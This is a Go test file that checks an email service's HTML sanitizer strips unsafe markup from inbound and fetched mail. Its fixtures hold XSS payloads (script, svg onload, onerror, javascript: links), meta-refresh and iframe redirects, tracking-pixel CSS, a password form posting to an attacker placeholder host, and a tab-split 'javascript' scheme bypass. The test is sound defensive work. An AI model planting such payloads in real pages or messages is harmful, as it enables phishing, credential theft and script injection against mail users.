package mailbox

import (
	"strings"
	"testing"
	"time"

	"github.com/fastagi/zmail/api/internal/domain"
)

func TestMailResponsesSanitizeUnsafeHTML(t *testing.T) {
	malicious := `<!doctype html><html><head>` +
		`<meta http-equiv="refresh" content="0;url=https://attacker.example/open?id=target">` +
		`<base href="https://attacker.example/">` +
		`<link rel="stylesheet" href="https://attacker.example/x.css">` +
		`</head><body>` +
		`<!-- <a href="https://evil.example/login">Sign in</a> -->` +
		`<p id="greeting" style="color:#111;background:url(https://attacker.example/px)">Use code <b>482913</b></p>` +
		`<script>alert(1)</script>` +
		`<iframe src="https://attacker.example/phish"></iframe>` +
		`<svg onload="alert(1)"><script>alert(2)</script></svg>` +
		`<img src="https://cdn.example/logo.png" onerror="alert(1)" alt="Logo">` +
		`<img src="data:image/svg+xml;base64,PHN2Zy8+">` +
		`<img src="cid:inline-1@example.com" alt="Inline">` +
		`<a href="javascript:alert(1)" onclick="alert(2)">Bad</a>` +
		`<a href="https://safe.example/docs">Docs</a>` +
		`<form action="https://attacker.example/steal"><input name="pw"></form>` +
		`</body></html>`

	msg := &domain.MailMessage{
		ID:        99,
		MailboxID: 3,
		Direction: domain.MailDirectionInbound,
		Subject:   "Welcome",
		HTMLBody:  malicious,
	}

	assertSanitized := func(label, got string) {
		t.Helper()
		lower := strings.ToLower(got)
		for _, forbidden := range []string{
			"<meta", "http-equiv", "<base", "<link", "<script", "alert(1)", "alert(2)",
			"<iframe", "<svg", "onload", "onerror", "onclick", "javascript:",
			"<form", "<input", "<!--", "data:image/svg+xml", "url(https://attacker.example",
		} {
			if strings.Contains(lower, forbidden) {
				t.Errorf("%s leaked forbidden markup %q in %q", label, forbidden, got)
			}
		}
		for _, expected := range []string{
			`id="greeting"`,
			`color:#111`,
			`src="https://cdn.example/logo.png"`,
			`src="cid:inline-1@example.com"`,
			`href="https://safe.example/docs"`,
			`Docs`,
		} {
			if !strings.Contains(got, expected) {
				t.Errorf("%s dropped legitimate content %q in %q", label, expected, got)
			}
		}
	}

	masked := toMailMessageResponse(msg)
	assertSanitized("masked response", masked.HTMLBody)
	if strings.Contains(masked.HTMLBody, "482913") || !masked.SecretsMasked {
		t.Fatalf("expected secret code to remain masked, got %q (masked=%v)", masked.HTMLBody, masked.SecretsMasked)
	}

	revealed := toRevealedMailMessageResponse(msg)
	assertSanitized("revealed response", revealed.HTMLBody)
	if !strings.Contains(revealed.HTMLBody, "482913") {
		t.Fatalf("expected revealed response to preserve safe code text, got %q", revealed.HTMLBody)
	}
}

func TestExternalCopiesSanitizeHTMLBody(t *testing.T) {
	conn := &domain.ExternalMailConnection{
		MailboxID: 5,
		Provider:  domain.ExternalMailProviderGmail,
	}
	fetched := []ExternalMessage{
		{
			ExternalID:  "ext-1",
			FromAddress: "sender@example.com",
			Subject:     "Hello",
			HTMLBody:    `<meta http-equiv="refresh" content="0;url=https://evil.example"><p>Hi</p><script>x()</script>`,
			ReceivedAt:  time.Now().UTC(),
		},
	}

	svc := &service{}
	copies := svc.externalCopies(conn, fetched, time.Now().UTC())
	if len(copies) != 1 {
		t.Fatalf("expected 1 copy, got %d", len(copies))
	}
	lower := strings.ToLower(copies[0].HTMLBody)
	if strings.Contains(lower, "<meta") || strings.Contains(lower, "<script") {
		t.Fatalf("external copy retained unsafe HTML: %q", copies[0].HTMLBody)
	}
	if !strings.Contains(copies[0].HTMLBody, "<p>Hi</p>") {
		t.Fatalf("external copy lost safe HTML: %q", copies[0].HTMLBody)
	}
}

func TestSanitizeMailHTMLStyleAndControlCharEdges(t *testing.T) {
	safeStyle := sanitizeMailHTML(`<style>p { color: #333; font-size: 14px; }</style><p>Ok</p>`)
	if !strings.Contains(safeStyle, `<style>p { color: #333; font-size: 14px; }</style>`) {
		t.Fatalf("safe style block dropped: %q", safeStyle)
	}

	unsafeStyle := sanitizeMailHTML(`<style>@import url("https://evil.example/a.css");</style><p>Ok</p>`)
	if strings.Contains(strings.ToLower(unsafeStyle), "@import") || strings.Contains(strings.ToLower(unsafeStyle), "url(") {
		t.Fatalf("unsafe style block leaked: %q", unsafeStyle)
	}

	imageSetInline := sanitizeMailHTML(`<div style="color:#111;background-image:image-set('https://attacker.example/open.png' 1x)">Hi</div>`)
	if strings.Contains(strings.ToLower(imageSetInline), "image-set(") {
		t.Fatalf("inline image-set leaked: %q", imageSetInline)
	}
	if !strings.Contains(imageSetInline, "color:#111") {
		t.Fatalf("safe inline style dropped beside image-set: %q", imageSetInline)
	}

	imageSetBlock := sanitizeMailHTML(`<style>body { background-image: -webkit-image-set("https://attacker.example/open.png" 1x); }</style><p>Hi</p>`)
	if strings.Contains(strings.ToLower(imageSetBlock), "image-set(") {
		t.Fatalf("style block image-set leaked: %q", imageSetBlock)
	}

	ctrlHref := sanitizeMailHTML("<a href=\"java\tscript:alert(1)\">click</a><a href=\"#section\">jump</a>")
	if strings.Contains(strings.ToLower(ctrlHref), "javascript") || strings.Contains(strings.ToLower(ctrlHref), "script:") {
		t.Fatalf("control-char scheme bypass leaked: %q", ctrlHref)
	}
	if !strings.Contains(ctrlHref, `href="#section"`) {
		t.Fatalf("fragment href dropped: %q", ctrlHref)
	}
}

